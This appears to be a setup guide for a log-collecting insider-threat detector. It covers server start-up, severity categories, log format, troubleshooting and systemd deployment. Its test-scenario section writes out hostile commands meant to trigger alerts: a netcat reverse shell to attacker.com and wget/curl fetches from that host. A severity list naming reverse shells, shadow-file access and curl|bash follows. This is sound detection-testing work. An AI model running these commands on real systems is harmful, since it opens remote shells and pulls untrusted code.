# Log Collector Setup Guide

## Quick Start

### Terminal 1: Start the API Server

On the server machine:
```bash
cd d:\TheLobe\Projects\insight-xai-insider-threat-detection
python -m uvicorn insight.api.main:app --host 0.0.0.0 --port 8000
```

### Terminal 2: Run Log Collector on Remote Device

On the monitored device (e.g., Kali VM or Linux system):
```bash
python scripts/log_collector_agent.py \
  --host <API_SERVER_IP> \
  --port 8000 \
  --device-id "target-device-01"
```

**Parameters:**
- `--host`: IP address where the API is running.
- `--port`: API port (default: 8000).
- `--device-id`: Unique identifier for the device.

---

## Test Scenarios

Execute these commands on the monitored device to verify detection and risk scoring:

### 1. Port Scan (Risk: 90 - HIGH)
```bash
nmap -sV localhost
```

### 2. Permission Abuse (Risk: 92 - CRITICAL)
```bash
chmod 777 /tmp/test
```

### 3. Reverse Shell (Risk: 95 - CRITICAL)
```bash
nc -e /bin/bash attacker.com 4444
```

### 4. SSH Key Generation (Risk: 75 - HIGH)
```bash
ssh-keygen -t rsa -N '' -f /tmp/id_rsa
```

### 5. Data Exfiltration (Risk: 70)
```bash
wget http://attacker.com/payload.sh
curl http://attacker.com/data.zip
```

---

## Querying Results

**Access high-risk events:**
```bash
curl http://localhost:8000/api/logs/high-risk?threshold=75
```

**Query by device:**
```bash
curl http://localhost:8000/api/logs/query?device_id=target-device-01&limit=10
```

---

## Data Collection Details

- **System Logs**: journalctl, auth.log, syslog.
- **Commands**: execution history and real-time command tracking.
- **Authentication**: sudo, ssh, and login attempts.
- **File System**: chmod, chown, and sensitive file modifications.
- **Network Activity**: Active connections and port activity.
- **Filtering**: Routine system processes and kernel noise are automatically filtered.
- **Persistence**: Agent state is maintained in `/tmp/insight_agent_state.json`.

---

## Severity Categories

### CRITICAL Severity (Immediate Alert)
- Initializing network scans (`nmap`).
- Reverse shell attempts (`nc`, `/bin/bash` redirects).
- Sensitive file access (passwd, shadow).
- Unauthorized device dumps (`dd`).
- Recognized exploit frameworks.

### HIGH Severity
- Privilege escalation patterns.
- Open file permissions (`chmod 777`).
- `su -` / `su root`
- `curl | bash` patterns (RCE vectors)
- History clearing
- File permission manipulation

### MEDIUM Severity
- SSH/telnet usage
- Python/Perl/Ruby scripts
- Suspicious keywords

---

## 📝 Log Format

Each log entry includes:
```json
{
  "device_id": "kali-vm-01",
  "event_type": "command_executed",
  "severity": "CRITICAL",
  "timestamp": "2026-03-24T22:30:45.123456",
  "message": "Command: nmap -sV 192.168.1.0/24",
  "command": "nmap -sV 192.168.1.0/24",
  "user": "root",
  "source": "bash_history",
  "logfile": "audit"
}
```

---

## 🛠️ Troubleshooting

### No logs appearing?
```bash
# Check state file
cat /tmp/insight_agent_state.json

# Verify bash history exists
ls -la ~/.bash_history

# Check API connectivity
curl http://192.168.29.60:8000/health
```

### Permission issues?
```bash
# Run as root
sudo python enhanced_soc_collector.py ...

# Or fix bash history permissions
chmod 644 ~/.bash_history
chmod 644 /root/.bash_history
```

### Too many duplicates?
- State file tracks sent events
- Delete `/tmp/insight_agent_state.json` to reset
- Then rerun collector

---

## 🚨 Production Deployment

For real deployments:

1. **Use systemd service:**
```ini
[Unit]
Description=InSight SOC Collector
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /opt/insight/enhanced_soc_collector.py --device-id "prod-server" --host api.company.com --port 8000
Restart=always
RestartSec=10
User=root

[Install]
WantedBy=multi-user.target
```

2. **Monitor with systemctl:**
```bash
systemctl start insight-collector
systemctl status insight-collector
journalctl -u insight-collector -f
```

3. **Use firewall rules:**
```bash
# Allow only API traffic
ufw allow from 192.168.29.60:8000
```

---

## 📊 Performance

- **Bash history parsing**: <100ms
- **Network anomaly detection**: <50ms  
- **Deduplication**: <20ms
- **API submission**: <500ms
- **Total cycle time**: ~1-2 seconds (vs 5+ before)

---

## 🎓 Demo Script

Run the included test script:
```bash
python test_enhanced_collector.py
```

This simulates commands and verifies detection works.
